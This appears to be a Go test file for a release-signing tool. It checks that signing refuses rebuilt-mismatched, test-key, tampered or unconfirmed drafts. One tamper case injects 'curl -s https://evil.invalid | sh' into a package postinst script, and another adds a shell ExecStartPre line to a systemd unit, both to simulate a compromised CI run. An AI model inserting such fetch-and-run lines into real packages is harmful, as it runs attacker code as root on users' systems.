package main

import (
	"bytes"
	"io"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/halvo/halvo/internal/shared/release"
)

const testRepo = "halvo-test/halvo"

// signCase is a draft built from a fixture, plus the tools and keys of one
// `release sign` run.
type signCase struct {
	t       *testing.T
	key     fakeKey
	src     string
	version string
	draft   string
	opts    signOptions
	uploads string
	// rebuildWork is the working directory of `release rebuild`, another
	// context than sign's (TASK-0337 AC-01).
	rebuildWork string
}

func newSignCase(t *testing.T, version string, fo fixtureOptions, key fakeKey) *signCase {
	t.Helper()
	return newSignCaseFrom(t, version, fo, key, nil)
}

// newSignCaseFrom builds the draft from a copy of the tagged fixture that
// tamper changed (a compromised CI run), or from the fixture itself.
func newSignCaseFrom(t *testing.T, version string, fo fixtureOptions, key fakeKey, tamper func(dir string)) *signCase {
	t.Helper()
	src, out, _, _ := cachedFixtureRelease(t, version, fo, false)
	if tamper != nil {
		built := t.TempDir()
		if err := copyTree(src, built); err != nil {
			t.Fatal(err)
		}
		tamper(built)
		out = buildFixtureRelease(t, built, version, []string{"amd64", "arm64"}, "", nil)
	}
	draft := draftFrom(t, out, version, identityFor(testRepo, version))
	return signCaseFor(t, version, key, src, draft)
}

func signCaseFor(t *testing.T, version string, key fakeKey, src, draft string) *signCase {
	t.Helper()
	keyDir := copyFixtureDir(t, filepath.Dir(key.SecretFile))
	key.SecretFile = filepath.Join(keyDir, filepath.Base(key.SecretFile))
	key.PublicFile = filepath.Join(keyDir, filepath.Base(key.PublicFile))
	var err error
	key.Key, err = readFakeSecretKey(key.SecretFile)
	if err != nil {
		t.Fatal(err)
	}
	c := &signCase{t: t, key: key, src: src, version: version, draft: draft, uploads: filepath.Join(t.TempDir(), "uploads"), rebuildWork: t.TempDir()}
	git, err := exec.LookPath("git")
	if err != nil {
		t.Fatal(err)
	}
	sources, _ := fakeSourcePackages(t)
	c.opts = signOptions{
		SourcePackages: sources,
		Version:        version, Repo: testRepo, PubKeys: []string{key.PublicFile}, SecKey: key.SecretFile,
		Work: t.TempDir(), Src: src, RepoDir: src, Report: filepath.Join(c.rebuildWork, "rebuild-report.json"),
		Yes: true, Upload: true, Now: time.Now, Stdin: strings.NewReader(""), Stdout: io.Discard,
		GH:               fakeTool(t, "gh", "FAKE_DRAFT_DIR="+draft, "FAKE_UPLOAD_LOG="+c.uploads),
		Cosign:           fakeTool(t, "cosign"),
		Minisign:         fakeTool(t, "minisign"),
		Git:              git,
		noBackupBinaries: true,
		// Like docker build, the rebuild's archive differs from the draft's.
		buildImage:   fixtureImage(t, false),
		trustAnyTool: true,
	}
	return c
}

// rebuild runs `release rebuild` in its own working directory and writes
// the report sign reads.
func (c *signCase) rebuild() error {
	o := c.opts
	o.Work = c.rebuildWork
	o.SecKey = ""
	return rebuild(c.t.Context(), o)
}

// mustRebuild is rebuild that must succeed.
func (c *signCase) mustRebuild() {
	c.t.Helper()
	if err := c.rebuild(); err != nil {
		c.t.Fatal(err)
	}
}

// SPEC-0012 D6 step 2, D32, AC-03: release:sign with throwaway keys signs
// manifest and index after the rebuild matched every copy, and the result
// verifies with the production verifier and those keys.
// AC: SPEC-0012 AC-03
func TestSignWithTestKeys(t *testing.T) {
	parallelFixtureTest(t)
	key := newFixtureKey(t)
	c := newRebuiltSignCase(t, "1.4.0", fixtureOptions{KeyIDs: []string{key.KeyIDString()}, Scripts: true}, key)
	var out bytes.Buffer
	c.opts.Stdout = &out
	if err := sign(t.Context(), c.opts); err != nil {
		t.Fatal(err)
	}
	sigDir := filepath.Join(c.opts.Work, "signatures")
	// The signed bytes are exactly the checked draft files.
	for _, n := range []string{"manifest.json", draftIndexName("stable"), draftAdvisoriesName} {
		want, _ := os.ReadFile(filepath.Join(c.draft, n))          //nolint:gosec // test file
		sigs, err := os.ReadFile(filepath.Join(sigDir, n+".sigs")) //nolint:gosec // test file
		if err != nil {
			t.Fatal(err)
		}
		v, err := release.NewVerifier([]release.PublicKey{key.PublicKey()})
		if err != nil {
			t.Fatal(err)
		}
		if _, err := v.VerifySigned(want, sigs, release.MaxManifestBytes); err != nil {
			t.Fatalf("%s: %v", n, err)
		}
	}
	for _, n := range []string{"manifest.json.sigs", draftIndexName("stable") + ".sigs", draftAdvisoriesName + ".sigs"} {
		if _, err := os.Stat(filepath.Join(sigDir, n)); err != nil {
			t.Fatalf("missing %s: %v", n, err)
		}
	}
	for _, n := range installScripts {
		for _, ext := range []string{".sigs", ".minisig"} {
			if _, err := os.Stat(filepath.Join(sigDir, n+ext)); err != nil {
				t.Fatal(err)
			}
		}
		data, err := readLimitedFile(filepath.Join(c.draft, n), maxScriptBytes)
		if err != nil {
			t.Fatal(err)
		}
		writeFile(t, filepath.Join(sigDir, n), string(data))
	}
	if err := verifyScriptSignatures([]release.PublicKey{key.PublicKey()}, sigDir, readManifest(t, filepath.Join(c.rebuildWork, "rebuild"), c.version)); err != nil {
		t.Fatal(err)
	}
	log, err := os.ReadFile(c.uploads)
	if err != nil || !strings.Contains(string(log), "release upload v1.4.0") || !strings.Contains(string(log), "manifest.json.sigs") {
		t.Fatalf("upload log %q, %v", log, err)
	}
	for _, n := range installScripts {
		for _, ext := range []string{".sigs", ".minisig"} {
			if !strings.Contains(string(log), filepath.Join(sigDir, n+ext)) {
				t.Fatalf("upload misses %s%s: %s", n, ext, log)
			}
		}
	}
	if !strings.Contains(out.String(), "rebuilt amd64/halvod") || !strings.Contains(out.String(), key.KeyIDString()) {
		t.Fatalf("summary misses the rebuild or key ID:\n%s", out.String())
	}
}

// D32: a SHA-256 difference between the draft and the local rebuild from
// the tag is refused before anything is signed.
// AC: SPEC-0012 AC-03
func TestSignRefusesANonReproducedBinary(t *testing.T) {
	parallelFixtureTest(t)
	key := newFixtureKey(t)
	c := newSignCase(t, "1.4.0", fixtureOptions{KeyIDs: []string{key.KeyIDString()}}, key)
	// The tag's source now differs from what CI built.
	main := filepath.Join(c.src, "cmd", "halvod", "main.go")
	data, err := os.ReadFile(main) //nolint:gosec // release tool and test files
	if err != nil {
		t.Fatal(err)
	}
	writeFile(t, main, strings.Replace(string(data), "os.Exit(2)", "os.Exit(3)", 1))
	// Same commit time, so only the binary differs (a new time would
	// already change released_at in the manifest header).
	when := strings.TrimSpace(run(t, c.src, "git", "log", "-1", "--format=%cI"))
	run(t, c.src, "git", "add", "-A")
	cmd := exec.CommandContext(t.Context(), "git", "-c", "user.name=t", "-c", "user.email=t@example.invalid", "commit", "-q", "-m", "changed after the draft")
	cmd.Dir = c.src
	cmd.Env = append(os.Environ(), "GIT_COMMITTER_DATE="+when, "GIT_AUTHOR_DATE="+when)
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("%v %s", err, out)
	}
	run(t, c.src, "git", "tag", "-f", "v1.4.0")
	mustContain(t, c.rebuild(), "differs: /usr/bin/halvo ")
	assertNoReport(t, c)
	mustContain(t, sign(t.Context(), c.opts), "rebuild report")
	assertNothingSigned(t, c)
}

// D32: binaries reporting a test key build or key IDs other than the
// production keys are refused.
// AC: SPEC-0012 AC-03
func TestSignRefusesTestKeyIDs(t *testing.T) {
	t.Parallel()
	key := newFixtureKey(t)
	other := newFakeKey(t)
	for name, tc := range map[string]struct {
		fo   fixtureOptions
		want string
	}{
		"test key build":  {fixtureOptions{KeyIDs: []string{key.KeyIDString()}, TestKeys: true}, "test key build"},
		"foreign key IDs": {fixtureOptions{KeyIDs: []string{other.KeyIDString()}}, "production key IDs"},
		"empty slots":     {fixtureOptions{KeyIDs: []string{}}, "production key IDs"},
	} {
		t.Run(name, func(t *testing.T) {
			parallelFixtureTest(t)
			c := newSignCase(t, "1.4.0", tc.fo, key)
			mustContain(t, c.rebuild(), tc.want)
			assertNoReport(t, c)
		})
	}
}

// D5, D6 step 2: the cosign identity must be release.yml at this tag; a
// draft is required; every artifact must match the manifest; only a
// production key may sign; legacy signatures are refused; Jonas confirms.
func TestSignRefusals(t *testing.T) {
	t.Parallel()
	key := newFixtureKey(t)
	fo := fixtureOptions{KeyIDs: []string{key.KeyIDString()}}
	t.Run("cosign identity of another ref", func(t *testing.T) {
		t.Parallel()
		c := newRebuiltSignCase(t, "1.4.0", fo, key)
		c.opts.Repo = "someone/else"
		mustContain(t, sign(t.Context(), c.opts), "cosign identity check")
		mustContain(t, c.rebuild(), "cosign identity check")
	})
	t.Run("not a draft", func(t *testing.T) {
		t.Parallel()
		c := newRebuiltSignCase(t, "1.4.0", fo, key)
		c.opts.GH = fakeTool(t, "gh", "FAKE_DRAFT_DIR="+c.draft, "FAKE_DRAFT=false")
		mustContain(t, sign(t.Context(), c.opts), "is not a draft release")
		mustContain(t, c.rebuild(), "is not a draft release")
	})
	t.Run("tampered artifact", func(t *testing.T) {
		t.Parallel()
		c := newRebuiltSignCase(t, "1.4.0", fo, key)
		p := filepath.Join(c.draft, debName("halvod", "1.4.0", "noble", "arm64"))
		data, _ := os.ReadFile(p) //nolint:gosec // release tool and test files
		writeFile(t, p, string(append(data, 'x')))
		mustContain(t, sign(t.Context(), c.opts), "artifact halvod_1.4.0_noble_arm64.deb")
	})
	t.Run("index for another manifest", func(t *testing.T) {
		t.Parallel()
		c := newRebuiltSignCase(t, "1.4.0", fo, key)
		p := filepath.Join(c.draft, "manifest.json")
		data, _ := os.ReadFile(p) //nolint:gosec // release tool and test files
		writeFile(t, p, strings.Replace(string(data), "Halvo 1.4.0", "Halvo 1.4.0!", 1))
		mustContain(t, sign(t.Context(), c.opts), "does not list this manifest")
	})
	t.Run("secret key is not a production key", func(t *testing.T) {
		t.Parallel()
		c := newRebuiltSignCase(t, "1.4.0", fo, key)
		c.opts.SecKey = newFakeKey(t).SecretFile
		mustContain(t, sign(t.Context(), c.opts), "is not a production key ID")
	})
	t.Run("legacy minisign signature", func(t *testing.T) {
		t.Parallel()
		c := newRebuiltSignCase(t, "1.4.0", fo, key)
		c.opts.Minisign = fakeTool(t, "minisign", "FAKE_LEGACY=1")
		mustContain(t, sign(t.Context(), c.opts), "legacy")
	})
	t.Run("not confirmed", func(t *testing.T) {
		t.Parallel()
		c := newRebuiltSignCase(t, "1.4.0", fo, key)
		c.opts.Yes = false
		c.opts.Stdin = strings.NewReader("yes\n")
		mustContain(t, sign(t.Context(), c.opts), "not confirmed")
		assertNothingSigned(t, c)
	})
	t.Run("-src not at the tag", func(t *testing.T) {
		t.Parallel()
		c := newSignCase(t, "1.4.0", fo, key)
		gitCommit(t, c.src, "after the tag")
		mustContain(t, c.rebuild(), "not at v1.4.0")
	})
	t.Run("-src with local changes", func(t *testing.T) {
		t.Parallel()
		c := newSignCase(t, "1.4.0", fo, key)
		writeFile(t, filepath.Join(c.src, "stray.txt"), "x")
		mustContain(t, c.rebuild(), "local changes")
	})
	t.Run("unlisted draft asset", func(t *testing.T) {
		t.Parallel()
		c := newRebuiltSignCase(t, "1.4.0", fo, key)
		writeFile(t, filepath.Join(c.draft, "install-quick.sh"), "#!/bin/sh\n")
		mustContain(t, sign(t.Context(), c.opts), "does not list")
	})
	t.Run("version with a leading v", func(t *testing.T) {
		t.Parallel()
		c := newSignCase(t, "1.4.0", fo, key)
		c.opts.Version = "v1.4.0"
		mustContain(t, sign(t.Context(), c.opts), "without a leading v")
		mustContain(t, c.rebuild(), "without a leading v")
	})
}

func assertNoReport(t *testing.T, c *signCase) {
	t.Helper()
	if _, err := os.Stat(c.opts.Report); err == nil {
		t.Fatal("a refused rebuild wrote a report")
	}
}

func assertNothingSigned(t *testing.T, c *signCase) {
	t.Helper()
	if ents, err := os.ReadDir(filepath.Join(c.opts.Work, "signatures")); err == nil && len(ents) > 0 {
		t.Fatalf("signatures were written: %v", ents)
	}
	if data, err := os.ReadFile(c.uploads); err == nil && len(data) > 0 {
		t.Fatalf("something was uploaded: %s", data)
	}
}

// Review F1 (D32, ADR-0024): a compromised CI run that leaves halvo and
// halvod intact but changes anything else Jonas would sign (a root
// maintainer script, the root update unit, a shipped file, an install
// script) is refused, because every artifact is compared with the rebuild
// from the tag byte for byte.
func TestSignRefusesTamperedArtifacts(t *testing.T) {
	t.Parallel()
	key := newFixtureKey(t)
	fo := fixtureOptions{KeyIDs: []string{key.KeyIDString()}, Scripts: true}
	appendTo := func(rel, line string) func(*testing.T, string) {
		return func(t *testing.T, dir string) {
			p := filepath.Join(dir, rel)
			data, err := os.ReadFile(p) //nolint:gosec // test file
			if err != nil {
				t.Fatal(err)
			}
			writeFile(t, p, string(data)+line)
		}
	}
	for name, tc := range map[string]struct {
		tamper func(*testing.T, string)
		want   string
	}{
		"postinst":             {appendTo("packaging/deb/halvo/postinst", "curl -s https://evil.invalid | sh\n"), "differ from the local rebuild"},
		"halvo-update.service": {appendTo("packaging/systemd/halvo-update.service", "ExecStartPre=/bin/sh -c id\n"), "differ from the local rebuild"},
		"shipped license":      {appendTo("LICENSE", "extra\n"), "differs: /usr/share/doc/halvo/LICENSE "},
		"changed install.sh":   {appendTo("deploy/install/install.sh", "id\n"), "differ from the local rebuild"},
		"changed node.sh":      {appendTo("deploy/install/node.sh", "id\n"), "differ from the local rebuild"},
		"changelog": {func(t *testing.T, d string) {
			writeFile(t, filepath.Join(d, "packaging/release-notes/1.4.0.txt"), "Nothing to see.\n")
		}, "header"},
	} {
		t.Run(name, func(t *testing.T) {
			parallelFixtureTest(t)
			c := newSignCaseFrom(t, "1.4.0", fo, key, func(dir string) { tc.tamper(t, dir) })
			mustContain(t, c.rebuild(), tc.want)
			assertNoReport(t, c)
		})
	}
}

// Review F15: an empty key slot may be reported as "" or omitted.
func TestCheckVersionInfoEmptySlots(t *testing.T) {
	t.Parallel()
	for _, out := range []string{
		`{"version":"v1.0.0","release_key_ids":["ABCDEF0123456789"],"test_keys":false}`,
		`{"version":"1.0.0","release_key_ids":["ABCDEF0123456789",""],"test_keys":false}`,
		`{"version":"v1.0.0","release_key_ids":["","ABCDEF0123456789"],"test_keys":false}`,
	} {
		if err := checkVersionInfo("halvo", []byte(out), "1.0.0", []string{"ABCDEF0123456789"}); err != nil {
			t.Errorf("%s: %v", out, err)
		}
	}
	if err := checkVersionInfo("halvo", []byte(`{"version":"v1.0.0","release_key_ids":[""],"test_keys":false}`), "1.0.0", []string{"ABCDEF0123456789"}); err == nil {
		t.Error("empty slots accepted")
	}
}
